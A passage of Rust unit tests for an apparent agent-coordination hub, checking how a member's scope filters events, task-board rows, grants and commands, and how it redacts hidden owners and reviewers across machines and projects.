            crate::ca::RESERVED_HUB_ID,
            Body::TeamChanged(v1::TeamChanged {
                project_id: "p".into(),
                team_version: 3,
                upserted: vec![visible],
                ..Default::default()
            }),
        );
        assert!(scope.redact_team_roster(&visible).is_none());
    }

    #[test]
    fn quota_advice_for_a_local_board_follows_its_machine_grant() {
        use crate::dispatch::{route, Route};
        use crate::users::{Access, Role};

        let projects = BTreeSet::from(["laptop/p".to_string()]);
        let scope = Scope::from_view(projects.clone(), &View::default());
        for role in [Role::Member, Role::Viewer] {
            let who = Access {
                role,
                user: "user".into(),
                projects: Some(projects.clone()),
                session: String::new(),
                session_key: None,
            };
            let advice = |board_node: &str| v1::CommandRequest {
                command: Some(Command::TaskRouteAdviceGet(v1::TaskRouteAdviceGet {
                    project_id: "p".into(),
                    task_id: "t-1".into(),
                    board_node_id: board_node.into(),
                    ..Default::default()
                })),
                ..Default::default()
            };
            assert!(matches!(
                route(&who, Some(&scope), &advice("desktop")),
                Route::Forbidden { .. }
            ));
            for board_node in ["", "laptop"] {
                assert!(matches!(
                    route(&who, Some(&scope), &advice(board_node)),
                    Route::TaskRouteAdvice(_)
                ));
            }
            let quota = v1::CommandRequest {
                command: Some(Command::ProjectQuotaViewGet(v1::ProjectQuotaViewGet {
                    project_id: "p".into(),
                })),
                ..Default::default()
            };
            assert!(matches!(
                route(&who, Some(&scope), &quota),
                Route::ProjectQuotaView(_)
            ));
        }
    }

    #[test]
    fn a_helpers_parent_is_visible_only_when_its_own_project_is_granted() {
        let mut view = View::default();
        view.apply(&agent("laptop", "local-parent", "q"));
        view.apply(&agent("desktop", "remote-parent", "p"));
        let mut local = agent("laptop", "local-helper", "p");
        if let Some(Body::AgentStarted(start)) = &mut local.body {
            start.parent_agent_id = "local-parent".into();
        }
        view.apply(&local);
        let mut remote = agent("laptop", "remote-helper", "p");
        if let Some(Body::AgentStarted(start)) = &mut remote.body {
            start.parent_node_id = "desktop".into();
            start.parent_node_agent_id = "remote-parent".into();
            start.grant_id = "standing-grant".into();
        }
        view.apply(&remote);

        let limited_scope = Scope::from_view(["laptop/p".into()].into(), &view);
        let limited = limited_scope.filter_view(&view);
        assert!(limited.agents["laptop/local-helper"]
            .parent_agent_id
            .is_empty());
        let remote_helper = &limited.agents["laptop/remote-helper"];
        assert!(remote_helper.parent_node_id.is_empty());
        assert!(remote_helper.parent_node_agent_id.is_empty());

        let all_parents_scope = Scope::from_view(
            ["laptop/p".into(), "laptop/q".into(), "desktop/p".into()].into(),
            &view,
        );
        let all_parents = all_parents_scope.filter_view(&view);
        assert_eq!(
            all_parents.agents["laptop/local-helper"].parent_agent_id,
            "laptop/local-parent"
        );
        let remote_helper = &all_parents.agents["laptop/remote-helper"];
        assert_eq!(remote_helper.parent_node_id, "desktop");
        assert_eq!(remote_helper.parent_node_agent_id, "remote-parent");

        assert!(matches!(
            limited_scope.redact_helper_parent(&local).and_then(|event| event.body),
            Some(Body::AgentStarted(start)) if start.parent_agent_id.is_empty()
        ));
        assert!(matches!(
            limited_scope.redact_helper_parent(&remote).and_then(|event| event.body),
            Some(Body::AgentStarted(start)) if start.parent_node_id.is_empty()
                && start.parent_node_agent_id.is_empty() && start.grant_id.is_empty()
        ));
        let interrupted = ev(
            "laptop",
            Body::AgentInterrupted(v1::AgentInterrupted {
                agent_id: "remote-helper".into(),
                project_id: "p".into(),
                parent_node_id: "desktop".into(),
                parent_node_agent_id: "remote-parent".into(),
                ..Default::default()
            }),
        );
        assert!(matches!(
            limited_scope.redact_helper_parent(&interrupted).and_then(|event| event.body),
            Some(Body::AgentInterrupted(interrupted)) if interrupted.parent_node_id.is_empty()
                && interrupted.parent_node_agent_id.is_empty()
        ));
        for event in [&local, &remote, &interrupted] {
            assert!(all_parents_scope.redact_helper_parent(event).is_none());
        }
    }

    /// ADR-0156 slice 3 (t-3205 S3, agora-ac's condition): a node board's row carrying its holder's checkpoint goes only to a window that
    /// holds the project on the board's machine, where the holder (the row's claimer, an agent of that machine in that project) is
    /// visible; it reaches no other window, so the checkpoint never names a holder where the claimer would be hidden.
    #[test]
    fn a_node_boards_checkpoint_goes_only_where_its_row_goes() {
        let row = ev(
            "laptop",
            Body::LocalTaskBoardChanged(v1::LocalTaskBoardChanged {
                team_only: false,
                project_id: "p".into(),
                revision: 2,
                state: 0,
                task: Some(v1::local_task_board_changed::Task::Upsert(
                    v1::LocalTaskBoardRow {
                        task_id: "t-1".into(),
                        claimed_by_agent_id: "laptop/a".into(),
                        checkpoint: Some(v1::TaskCheckpoint {
                            holder_agent_id: "laptop/a".into(),
                            summary: "parser done".into(),
                            claim_revision: 1,
                            ..Default::default()
                        }),
                        ..Default::default()
                    },
                )),
            }),
        );
        assert!(scope(&["laptop/p"]).admit(&row));
        for other in [&["desk/p"][..], &["laptop/q"][..], &[][..]] {
            assert!(!scope(other).admit(&row), "{other:?}");
        }
    }

    /// ADR-0049 Amendment B addendum (t-945): a hub task row, as the hub's `TaskChanged` makes it.
    fn hub_task(id: &str, owner: &str) -> Event {
        ev(
            crate::ca::RESERVED_HUB_ID,
            Body::TaskChanged(v1::TaskChanged {
                task_id: id.into(),
                project_id: "p".into(),
                title: format!("title of {id}"),
                claimed_by_agent_id: owner.into(),
                done: false,
                owner_redacted: false,
                flow_run: None,
                reviews: None,
            }),
        )
    }

    fn anchor(agent: &str) -> v1::TaskAnchor {
        v1::TaskAnchor {
            agent_id: agent.into(),
            captured_at_ms: 5,
            context: Some(v1::TaskOwnerContext {
                branch: format!("branch-of-{agent}"),
                ..Default::default()
            }),
        }
    }

    fn released(by: &str, reason: &str) -> v1::TaskFields {
        v1::TaskFields {
            released_by: by.into(),
            release_reason: reason.into(),
            created_by: "person-1".into(),
            labels: vec!["qa".into()],
            ..Default::default()
        }
    }

    /// Project `p` shared by machines `alpha` and `beta`: `t-1` held on alpha, `t-2` held on beta (given back once on beta, its report
    /// by beta's agent), `t-3` open and last given back on alpha, and a legacy row alpha wrote itself.
    fn shared_board() -> View {
        let mut v = View::default();
        for e in [
            hub_task("t-1", "alpha/a"),
            hub_task("t-2", "beta/b"),
            hub_task("t-3", ""),
            ev(
                "alpha",
                Body::TaskChanged(v1::TaskChanged {
                    task_id: "t-9".into(),
                    project_id: "p".into(),
                    title: "legacy".into(),
                    claimed_by_agent_id: "a".into(),
                    done: false,
                    owner_redacted: false,
                    flow_run: None,
                    reviews: None,
                }),
            ),
        ] {
            v.apply(&e);
        }
        let t1 = Arc::make_mut(v.tasks.get_mut("p/t-1").unwrap());
        t1.anchor = Some(anchor("alpha/a"));
        t1.pickup_eligible = true;
        let t2 = Arc::make_mut(v.tasks.get_mut("p/t-2").unwrap());
        t2.anchor = Some(anchor("beta/b"));
        t2.fields = Some(released("beta/b", "the build is red"));
        Arc::make_mut(v.tasks.get_mut("p/t-3").unwrap()).fields =
            Some(released("alpha/a", "blocked"));
        v.review_projects.insert("p".into());
        v.task_reviews.insert(
            "p/t-2".into(),
            v1::TaskReview {
                report_revision: 1,
                reporting_agent_id: "beta/b".into(),
                reviewer_id: "person-1".into(),
                ..Default::default()
            },
        );
        v
    }

    /// ADR-0049 Amendment B addendum: a scoped window that opted in gets the shared board of a project it holds on any machine; a task
    /// held where it does not hold the project keeps its title and status with its owner, anchor, give-back and reporter left out
    /// (each by its own agent) and `owner_hidden` set. A window that did not opt in, or holds no machine of the project, gets none; one
    /// that holds every machine sees every owner.
    #[test]
    fn a_window_that_opted_in_gets_its_projects_shared_board_with_hidden_agents_left_out() {
        let view = shared_board();
        let cut = scope(&["alpha/p"]).with_shared_boards().filter_view(&view);
        let keys: Vec<&str> = cut.tasks.keys().map(String::as_str).collect();
        assert_eq!(keys, ["p/t-1", "p/t-2", "p/t-3"], "no legacy row");
        let t1 = &cut.tasks["p/t-1"];
        assert_eq!((t1.owner.as_str(), t1.owner_hidden), ("alpha/a", false));
        assert_eq!(t1.anchor, Some(anchor("alpha/a")));
        assert!(!t1.pickup_eligible, "pickup is the owner's");
        let t2 = &cut.tasks["p/t-2"];
        assert_eq!(
            (t2.owner.as_str(), t2.owner_hidden, t2.title.as_str()),
            ("", true, "title of t-2")
        );
        assert_eq!(t2.anchor, None);
        let f2 = t2.fields.as_ref().unwrap();
        assert_eq!(
            (f2.released_by.as_str(), f2.release_reason.as_str()),
            ("", "")
        );
        assert_eq!(
            (f2.created_by.as_str(), f2.labels.clone()),
            ("person-1", vec!["qa".to_string()])
        );
        let t3 = &cut.tasks["p/t-3"];
        assert_eq!(
            (t3.owner.as_str(), t3.owner_hidden),
            ("", false),
            "open, not hidden"
        );
        assert_eq!(t3.fields.as_ref().unwrap().released_by, "alpha/a");
        let review = &cut.task_reviews["p/t-2"];
        assert_eq!(
            (
                review.reporting_agent_id.as_str(),
                review.reviewer_id.as_str()
            ),
            ("", "person-1")
        );
        assert!(cut.review_projects.contains("p"));
        // The hub's own view is untouched.
        assert_eq!(view.tasks["p/t-2"].owner, "beta/b");

        for (granted, opted) in [
            (&["alpha/p"][..], false),
            (&["alpha/q"][..], true),
            (&["gamma/p"][..], false),
        ] {
            let s = scope(granted);
            let s = if opted { s.with_shared_boards() } else { s };
            let cut = s.filter_view(&view);
            assert!(
                cut.tasks.is_empty() && cut.task_reviews.is_empty(),
                "{granted:?} {opted}"
            );
        }
        let both = scope(&["alpha/p", "beta/p"])
            .with_shared_boards()
            .filter_view(&view);
        assert_eq!(
            (
                both.tasks["p/t-2"].owner.as_str(),
                both.tasks["p/t-2"].owner_hidden
            ),
            ("beta/b", false)
        );
        assert_eq!(both.task_reviews["p/t-2"].reporting_agent_id, "beta/b");
    }

    #[test]
    fn project_notice_hints_reach_only_the_members_visible_shared_boards() {
        let hint = |producer: &str, project: &str| Event {
            producer_id: producer.into(),
            body: Some(Body::ProjectNoticesChanged(v1::ProjectNoticesChanged {
                project_id: project.into(),
            })),
            ..Default::default()
        };
        let from_hub = crate::ca::RESERVED_HUB_ID;
        let mut member = scope(&["alpha/p"])
            .with_shared_boards()
            .with_member_notice_hints();
        assert!(member.admit(&hint(from_hub, "p")));
        assert!(!member.admit(&hint(from_hub, "private")));
        assert!(!member.admit(&hint("alpha", "p")));
        assert!(!scope(&["alpha/p"])
            .with_shared_boards()
            .admit(&hint(from_hub, "p")));
        assert!(!scope(&["alpha/p"])
            .with_member_notice_hints()
            .admit(&hint(from_hub, "p")));
    }

    /// ADR-0049 Amendment B addendum: a window that opted in is let the hub's shared-board events of its projects through, each
    /// projected as the snapshot's rows are; a body the projection does not know is dropped, never passed as it is. Without the opt-in,
    /// from a node, or for a project it does not hold, none is let through.
    #[test]
    fn shared_board_events_are_projected_for_a_window_that_opted_in_and_any_other_body_is_dropped()
    {
        let hub = crate::ca::RESERVED_HUB_ID;
        let mut s = scope(&["alpha/p"]).with_shared_boards();
        let changed = |owner: &str| hub_task("t-1", owner);
        // A claim moving from a visible agent to a hidden one.
        for (owner, shown, redacted) in [
            ("alpha/a", "alpha/a", false),
            ("beta/b", "", true),
            ("", "", false),
        ] {
            assert!(s.admit(&changed(owner)));
            let Some(Body::TaskChanged(e)) =
                s.project_board_event(&changed(owner)).and_then(|e| e.body)
            else {
                panic!("projected");
            };
            assert_eq!(
                (e.claimed_by_agent_id.as_str(), e.owner_redacted),
                (shown, redacted),
                "{owner}"
            );
        }
        let anchored = |agent: &str| {
            ev(
                hub,
                Body::TaskAnchorChanged(v1::TaskAnchorChanged {
                    project_id: "p".into(),
                    task_id: "t-1".into(),
                    anchor: Some(anchor(agent)),
                }),
            )
        };
        let anchor_of = |e: Option<Event>| match e.and_then(|e| e.body) {
            Some(Body::TaskAnchorChanged(c)) => c.anchor,
            other => panic!("{other:?}"),
        };
        assert_eq!(
            anchor_of(s.project_board_event(&anchored("alpha/a"))),
            Some(anchor("alpha/a"))
        );
        assert_eq!(anchor_of(s.project_board_event(&anchored("beta/b"))), None);
        let fields = ev(
            hub,
            Body::TaskFieldsChanged(v1::TaskFieldsChanged {
                project_id: "p".into(),
                task_id: "t-2".into(),
                fields: Some(released("beta/b", "the build is red")),
                purged: false,
            }),
        );
        let Some(Body::TaskFieldsChanged(f)) = s.project_board_event(&fields).and_then(|e| e.body)
        else {
            panic!()
        };
        let f = f.fields.unwrap();
        assert_eq!(
            (
                f.released_by.as_str(),
                f.release_reason.as_str(),
                f.created_by.as_str()
            ),
            ("", "", "person-1")
        );
        let review = ev(
            hub,
            Body::TaskReviewChanged(v1::TaskReviewChanged {
                project_id: "p".into(),
                task_id: "t-2".into(),
                review: Some(v1::TaskReview {
                    reporting_agent_id: "beta/b".into(),
                    return_note: "what the person wrote".into(),
                    ..Default::default()
                }),
            }),
        );
        let Some(Body::TaskReviewChanged(r)) = s.project_board_event(&review).and_then(|e| e.body)
        else {
            panic!()
        };
        let r = r.review.unwrap();
        assert_eq!((r.reporting_agent_id, r.return_note), Default::default());
        let linked = ev(
            hub,
            Body::TaskParentLinked(v1::TaskParentLinked {
                project_id: "p".into(),
                task_id: "t-2".into(),
                parent_task_id: "t-1".into(),
            }),
        );
        assert_eq!(s.project_board_event(&linked).as_ref(), Some(&linked));

        // A body outside the projection's list: dropped (even one `admit` lets through on its own terms).
        let history = ev(
            hub,
            Body::TaskHistoryRecorded(v1::TaskHistoryRecorded::default()),
        );
        let started = agent("alpha", "a", "p");
        assert!(s.project_board_event(&history).is_none());
        assert!(s.project_board_event(&started).is_none());
        assert!(!Scope::is_board_event(&history) && !Scope::is_board_event(&started));
        assert!(Scope::is_board_event(&linked));

        // Not let through: without the opt-in, from a node, another project, or the rest of the board.
        assert!(!scope(&["alpha/p"]).admit(&changed("alpha/a")));
        assert!(!s.admit(&ev(
            "alpha",
            Body::TaskChanged(v1::TaskChanged {
                task_id: "t-1".into(),
                project_id: "p".into(),
                ..Default::default()
            })
        )));
        assert!(!scope(&["alpha/q"])
            .with_shared_boards()
            .admit(&changed("alpha/a")));
        assert!(!s.admit(&history));
        assert!(!s.admit(&ev(hub, Body::TaskPickedUp(v1::TaskPickedUp::default()))));
        assert!(!s.admit(&ev(
            hub,
            Body::TaskPickupEligible(v1::TaskPickupEligible {
                project_id: "p".into(),
                ..Default::default()
            })
        )));
    }

    /// ADR-0086 step 4 (t-947 4d-4): how the standby machine follows is the owner's to see, as its grant is: a member's window, even one
    /// granted every project of that machine, never gets it, and neither does any other scoped window.
    #[test]
    fn how_the_standby_follows_reaches_no_scoped_window() {
        let following = ev(
            crate::ca::RESERVED_HUB_ID,
            Body::StandbyFollowingChanged(v1::StandbyFollowingChanged {
                node_id: "laptop".into(),
                state: v1::StandbyFollowing::Behind as i32,
            }),
        );
        for granted in [
            &[][..],
            &["laptop/p"][..],
            &["laptop/p", "laptop/q", "n1/x"][..],
        ] {
            assert!(!scope(granted).admit(&following), "{granted:?}");
        }
        // As the grant, its neighbour, is.
        let grant = ev(
            crate::ca::RESERVED_HUB_ID,
            Body::StandbyGrantChanged(v1::StandbyGrantChanged::default()),
        );
        assert!(!scope(&["laptop/p"]).admit(&grant));
    }

    #[test]
    fn earlier_chat_uses_the_same_routed_agent_grant_as_live_history() {
        let mut s = scope(&["n1/mine"]);
        for (node, id, project) in [
            ("n1", "same", "mine"),
            ("n1", "other", "theirs"),
            ("n2", "same", "mine"),
        ] {
            s.admit(&agent(node, id, project));
        }
        let can_read = |node: &str, id: &str| {
            s.command_allowed(
                node,
                &C::ChatEarlierHistory(v1::ChatEarlierHistory {
                    agent_id: id.into(),
                    ..Default::default()
                }),
            )
        };
        // ADR-0199 Amendment C: and so do its pictures.
        let can_see = |node: &str, id: &str| {
            s.command_allowed(
                node,
                &C::AgentImageRead(v1::AgentImageRead {
                    agent_id: id.into(),
                    ..Default::default()
                }),
            )
        };
        for (node, id, may) in [
            ("n1", "same", true),
            ("n1", "other", false),
            ("n2", "same", false),
            ("n1", "n2/same", false),
        ] {
            assert_eq!(
                (can_read(node, id), can_see(node, id)),
                (may, may),
                "{node} {id}"
            );
        }
    }

    /// ADR-0150: the last reply follows the agent's grant, as watching it does: the person's own project's agent on that machine only.
    #[test]
    fn a_last_reply_needs_the_agents_grant() {
        let mut s = scope(&["n1/mine"]);
        for (node, id, project) in [
            ("n1", "same", "mine"),
            ("n1", "other", "theirs"),
            ("n2", "same", "mine"),
        ] {
            s.admit(&agent(node, id, project));
        }
        let can_read = |node: &str, id: &str| {
            s.command_allowed(
                node,
                &C::AgentLastReply(v1::AgentLastReply {
                    agent_id: id.into(),
                }),
            )
        };
        assert!(can_read("n1", "same"));
        assert!(!can_read("n1", "other"));
        assert!(!can_read("n2", "same"));
    }

    #[test]
    fn task_anchor_conversation_requires_owner_or_matching_member_scope() {
        use crate::dispatch::{route, Route};
        use crate::users::{Access, Role};

        let mut allowed = scope(&["n1/mine"]);
        let mut wrong = scope(&["n1/elsewhere"]);
        for scope in [&mut allowed, &mut wrong] {
            scope.admit(&agent("n1", "a", "mine"));
            scope.admit(&agent("n2", "a", "mine"));
        }
        let request = |target: &str| v1::CommandRequest {
            target_node: target.to_owned(),
            command: Some(C::TaskAnchorConversationRead(
                v1::TaskAnchorConversationRead {
                    agent_id: "a".into(),
                    conversation_id: vec![1; 16],
                    ..Default::default()
                },
            )),
            ..Default::default()
        };
        let access = |role, projects| Access {
            role,
            projects,
            user: "person".into(),
            session: String::new(),
            session_key: None,
        };
        let owner = access(Role::Owner, None);
        let member = access(Role::Member, Some(["n1/mine".into()].into_iter().collect()));
        let viewer = access(Role::Viewer, Some(["n1/mine".into()].into_iter().collect()));
        assert!(matches!(
            route(&owner, None, &request("n1")),
            Route::Forward
        ));
        assert!(matches!(
            route(&member, Some(&allowed), &request("n1")),
            Route::Forward
        ));
        assert!(matches!(
            route(&member, Some(&wrong), &request("n1")),
            Route::Forbidden { .. }
        ));
        assert!(matches!(
            route(&member, Some(&allowed), &request("n2")),
            Route::Forbidden { .. }
        ));
        assert!(matches!(
            route(&viewer, Some(&allowed), &request("n1")),
            Route::Forbidden { .. }
        ));
        assert!(matches!(
            route(&access(Role::Member, None), None, &request("n1")),
            Route::Forbidden { .. }
        ));
    }

    /// ADR-0088 Amendment A point 7: a member's window may get the preview suggestion of an agent in their projects (the connection
    /// then lets it through only to the person who started it), never one of another project's agent, nor one with no agent.
    #[test]
    fn a_preview_suggestion_passes_the_scope_only_for_an_agent_in_the_members_projects() {
        let mut s = scope(&["n1/p1"]);
        assert!(s.admit(&agent("n1", "a1", "p1")));
        assert!(!s.admit(&agent("n1", "a2", "p2")));
        let suggested = |id: &str| {
            ev(
                "n1",
                Body::PreviewSuggested(v1::PreviewSuggested {
                    agent_id: id.into(),
                    port: 3000,
                    note: String::new(),
                }),
            )
        };
        assert!(s.admit(&suggested("a1")));
        assert!(!s.admit(&suggested("a2")));
        assert!(!s.admit(&suggested("")));
        // Its withdrawal goes where the suggestion went (ADR-0088 Amendment B).
        let gone = |id: &str| {
            ev(
                "n1",
                Body::PreviewSuggestionGone(v1::PreviewSuggestionGone {
                    agent_id: id.into(),
                    port: 3000,
                }),
            )
        };
        assert!(s.admit(&gone("a1")));
        assert!(!s.admit(&gone("a2")));
        assert!(!s.admit(&gone("")));
    }

    /// ADR-0115: a grant given in an older spelling of a GitHub repository, an older node's event in that spelling and a newer node's
    /// folded one are the same project for a member: cut view, live events and commands agree. Another host keeps its case.
    #[test]
    fn a_member_granted_a_project_in_either_case_sees_it_in_both() {
        let root = "0123456789abcdef0123456789abcdef01234567";
        let (cased, folded) = (
            format!("github.com/O/Repo#{root}"),
            format!("github.com/o/repo#{root}"),
        );
        let mut full = View::default();
        for e in [
            checkout("n1", "c1", &cased),
            agent("n1", "a1", &cased),
            agent("n1", "a2", &folded),
        ] {
            full.apply(&e);
        }
        for granted in [format!("n1/{cased}"), format!("n1/{folded}")] {
            let s = Scope::from_view(BTreeSet::from([granted.clone()]), &full);
            let cut = s.filter_view(&full);
            assert!(cut.checkouts.contains_key("n1/c1"), "{granted}");
            assert!(cut.agents.contains_key("n1/a1") && cut.agents.contains_key("n1/a2"));
            let mut live = Scope::from_view(BTreeSet::from([granted.clone()]), &View::default());
            assert!(live.admit(&agent("n1", "a3", &cased)), "{granted}");
            assert!(live.admit(&agent("n1", "a4", &folded)), "{granted}");
            assert!(!live.admit(&agent("n2", "a5", &folded)), "{granted}");
            for project in [&cased, &folded] {
                let update = C::TaskUpdate(v1::TaskUpdate {
                    project_id: project.to_string(),
                    ..Default::default()
                });
                assert!(live.command_allowed("n1", &update), "{granted} {project}");
            }
        }
        let other = format!("git.example.org/O/Repo#{root}");
        let mut s = scope(&[&format!("n1/{other}")]);
        assert!(s.admit(&agent("n1", "a1", &other)));
        assert!(!s.admit(&agent(
            "n1",
            "a2",
            &format!("git.example.org/o/repo#{root}")
        )));
    }

    #[test]
    fn dispatch_requires_the_agent_to_belong_to_the_board_project_on_its_machine() {
        let folded = "github.com/team/repo#root";
        let mut full = View::default();
        for event in [
            agent("n1", "same", "github.com/Team/Repo#root"),
            agent("n1", "other", "other"),
            agent("n2", "same", folded),
        ] {
            full.apply(&event);
        }
        let scope = Scope::from_view([format!("n1/{folded}"), "n1/other".into()].into(), &full);
        let dispatch = |agent_id: &str| {
            C::TaskDispatch(v1::TaskDispatch {
                project_id: folded.into(),
                agent_id: agent_id.into(),
                ..Default::default()
            })
        };
        assert!(scope.command_allowed("n1", &dispatch("same")));
        assert!(!scope.command_allowed("n1", &dispatch("other")));
        assert!(!scope.command_allowed("n1", &dispatch("missing")));
        assert!(!scope.command_allowed("n2", &dispatch("same")));
    }

    /// t-3777 (ADR-0049): a member's window gives grants only for what it holds: a project of theirs on that machine (in any
    /// spelling the machine folds alike) or an agent in one. A grant for the whole machine, another machine's project, a project or an
    /// agent outside theirs, an empty id or an unknown kind of scope is refused.
    fn member_grants() -> (Scope, View) {
        let folded = "github.com/team/repo#root";
        let mut full = View::default();
        for event in [
            agent("n1", "mine", "github.com/Team/Repo#root"),
            agent("n1", "theirs", "other"),
            agent("n2", "far", folded),
        ] {
            full.apply(&event);
        }
        (
            Scope::from_view([format!("n1/{folded}")].into(), &full),
            full,
        )
    }

    fn grant_info(id: &str, scope: &str) -> v1::GrantInfo {
        v1::GrantInfo {
            grant_id: id.into(),
            scope: scope.into(),
            commands: vec!["terminal.input".into()],
            expires_at_ms: 10,
            signer_device_id: "d".into(),
            ..Default::default()
        }
    }

    #[test]
    fn a_member_may_grant_only_for_its_own_projects_and_their_agents() {
        let (s, _) = member_grants();
        let create = |scope: &str| {
            C::GrantCreate(v1::GrantCreate {
                grant_id: "g".into(),
                scope: scope.into(),
                commands: vec!["terminal.input".into()],
                ..Default::default()
            })
        };
        for ok in [
            "project:github.com/team/repo#root",
            "project:github.com/Team/Repo#root",
            "agent:mine",
        ] {
            assert!(s.command_allowed("n1", &create(ok)), "{ok}");
        }
        for refused in [
            "node",
            "project:other",
            "project:",
            "agent:theirs",
            "agent:far",
            "agent:missing",
            "agent:",
            "machine:n1",
            "",
            "project",
        ] {
            assert!(!s.command_allowed("n1", &create(refused)), "{refused}");
        }
        assert!(!s.command_allowed("n2", &create("project:github.com/team/repo#root")));
        assert!(!s.command_allowed("n2", &create("agent:far")));
        // Listing and ending go to a machine the person works on; what they show and end is checked against the machine's own list.
        assert!(s.command_allowed("n1", &C::GrantList(v1::GrantList {})));
        assert!(s.command_allowed(
            "n1",
            &C::GrantRevoke(v1::GrantRevoke {
                grant_id: "g".into()
            })
        ));
        assert!(!s.command_allowed("n3", &C::GrantList(v1::GrantList {})));
        assert!(!s.command_allowed(
            "n3",
            &C::GrantRevoke(v1::GrantRevoke {
                grant_id: "g".into()
            })
        ));
        assert!(Scope::answers_confined(&C::GrantList(v1::GrantList {})));
    }

    /// ADR-0163 (t-6381): a read of a card on a machine's own board is allowed only where the grant holds the project on that machine,
    /// and its answer comes back with no claim revision and no one behind its history.
    #[test]
    fn a_card_on_a_machines_own_board_is_read_only_with_the_project_there_and_answered_confined() {
        let s = Scope::from_view(["n1/p".to_owned()].into(), &View::default());
        let read = |project: &str| {
            C::TaskRead(v1::TaskRead {
                project_id: project.into(),
                task_id: "t-1".into(),
            })
        };
        assert!(s.command_allowed("n1", &read("p")));
        assert!(!s.command_allowed("n2", &read("p")));
        assert!(!s.command_allowed("n1", &read("q")));
        assert!(
            s.command_allowed("", &read("p")),
            "the shared board's, the hub's own"
        );
        assert!(Scope::answers_confined(&read("p")));
        use v1::TaskHistoryKind as Kind;
        let cases = [
            (Kind::Edited, "u", "", "", ""),
            (Kind::Edited, "", "n1/a", "", ""),
            (Kind::Edited, "", "", "n1/b", ""),
            (Kind::Edited, "", "", "", "note"),
            (Kind::Checkpoint, "", "", "", ""),
            (Kind::Transferred, "", "", "", ""),
            (Kind::FlowStep, "", "flow:triage", "", "note"),
            (Kind::Reopened, "", "flow:triage", "", "note"),
            (Kind::Edited, "", "flow:triage", "", ""),
            (Kind::FlowStep, "", "n1/a", "", ""),
            (Kind::FlowStep, "", "flow:", "", ""),
            (Kind::Reopened, "", "flow:n1/a", "", ""),
            (Kind::FlowStep, "u", "flow:triage", "", ""),
            (Kind::Reopened, "", "flow:triage", "n1/b", ""),
        ];
        let mut resp = v1::CommandResponse {
            request_id: "c".into(),
            result: Some(v1::command_response::Result::Ok(v1::CommandOk {
                result: Some(v1::command_ok::Result::TaskRead(v1::TaskReadResult {
                    detail: "Fix it".into(),
                    depends_on: vec!["t-0".into()],
                    history: cases
                        .into_iter()
                        .map(|(kind, user, actor, assignee, _)| v1::TaskHistoryEntry {
                            kind: kind as i32,
                            at_ms: 42,
                            actor_user_id: user.into(),
                            actor_agent_id: actor.into(),
                            assignee_agent_id: assignee.into(),
                            text: "note".into(),
                            ..Default::default()
                        })
                        .collect(),
                    claim_revision: 4,
                })),
            })),
        };
        assert!(s.confine_answer("n1", &mut resp, None));
        let Some(v1::command_response::Result::Ok(v1::CommandOk {
            result: Some(v1::command_ok::Result::TaskRead(r)),
        })) = &resp.result
        else {
            panic!("not a task read: {resp:?}");
        };
        assert_eq!(
            (r.detail.as_str(), r.depends_on.len(), r.claim_revision),
            ("Fix it", 1, 0)
        );
        assert_eq!(r.history.len(), cases.len());
        for (entry, (kind, user, actor, assignee, expected)) in r.history.iter().zip(cases) {
            assert!(
                entry.actor_user_id.is_empty()
                    && entry.actor_agent_id.is_empty()
                    && entry.assignee_agent_id.is_empty()
            );
            assert_eq!((entry.kind(), entry.at_ms), (kind, 42));
            assert_eq!(entry.text, expected, "{kind:?} {user}/{actor}/{assignee}");
        }
    }

    #[test]
    fn a_members_grant_list_keeps_each_record_even_when_the_signer_repeats() {
        let (scope, _) = member_grants();
        let signed = |id, target, device: &str, expires_at_ms| v1::GrantInfo {
            signer_device_id: device.into(),
            expires_at_ms,
            ..grant_info(id, target)
        };
        let project = "project:github.com/Team/Repo#root";
        let first = signed("g-3", project, "phone", 90);
        let second = signed("g-1", "agent:mine", "laptop", 50);
        let third = signed("g-2", "agent:mine", "phone", 70);
        for grants in [
            vec![],
            vec![first.clone()],
            vec![first.clone(), third.clone()],
            vec![first, second, third],
        ] {
            let devices: BTreeSet<_> = grants.iter().map(|g| g.signer_device_id.clone()).collect();
            let expected = v1::CommandResponse {
                request_id: "list-7".into(),
                result: Some(v1::command_response::Result::Ok(v1::CommandOk {
                    result: Some(v1::command_ok::Result::GrantList(v1::GrantListResult {
                        grants,
                        ..Default::default()
                    })),
                })),
            };
            let mut response = expected.clone();
            assert!(scope.confine_answer("n1", &mut response, Some(&devices)));
            assert_eq!(response, expected);
        }
    }

    #[test]
    fn a_member_sees_and_ends_only_the_grants_of_its_own_projects() {
        let (s, _) = member_grants();
        let mut helper = grant_info("approval-1", "agent:mine");
        helper.commands = vec!["mesh.agent_start".into()];
        helper.kind = "claude-code".into();
        helper.folder = "/home/owner/p".into();
        // The member's own devices are `d` (see `grant_info`); the owner's phone and another member's laptop signed grants for the
        // same project and agent.
        let signers: BTreeSet<String> = ["d".to_string(), "d-old".to_string()].into();
        let signed = |id: &str, scope: &str, by: &str| v1::GrantInfo {
            signer_device_id: by.into(),
            ..grant_info(id, scope)
        };
        let listed = || v1::GrantListResult {
            grants: vec![
                grant_info("g-project", "project:github.com/Team/Repo#root"),
                grant_info("g-agent", "agent:mine"),
                grant_info("g-node", "node"),
                grant_info("g-other", "project:other"),
                grant_info("g-theirs", "agent:theirs"),
                helper.clone(),
                signed(
                    "g-owners",
                    "project:github.com/Team/Repo#root",
                    "owner-phone",
                ),
                signed("g-colleague", "agent:mine", "d2"),
                signed("g-old-device", "agent:mine", "d-old"),
            ],
            remote_grants: vec![v1::RemoteGrantInfo {
                grant_id: "r-1".into(),
                ..Default::default()
            }],
            // ADR-0170 (t-5861 step 3): the owner's start grant for the machine, signed.
            start_grants: vec![v1::StartGrantInfo {
                grant: Some(v1::StartGrant {
                    grant_id: "s-1".into(),
                    project_id: "github.com/Team/Repo#root".into(),
                    signature: vec![1; 64],
                    ..Default::default()
                }),
                ..Default::default()
            }],
        };
        let mut resp = v1::CommandResponse {
            request_id: "c".into(),
            result: Some(v1::command_response::Result::Ok(v1::CommandOk {
                result: Some(v1::command_ok::Result::GrantList(listed())),
            })),
        };
        assert!(s.confine_answer("n1", &mut resp, Some(&signers)));
        let Some(v1::command_response::Result::Ok(v1::CommandOk {
            result: Some(v1::command_ok::Result::GrantList(l)),
        })) = &resp.result
        else {
            panic!("not a grant list: {resp:?}");
        };
        let ids: Vec<&str> = l.grants.iter().map(|g| g.grant_id.as_str()).collect();
        assert_eq!(ids, ["g-project", "g-agent", "g-old-device"]);
        assert!(l.remote_grants.is_empty());
        assert!(l.start_grants.is_empty());
        // Without the member's devices the list is not theirs to see at all.
        let mut unknown = v1::CommandResponse {
            request_id: "c".into(),
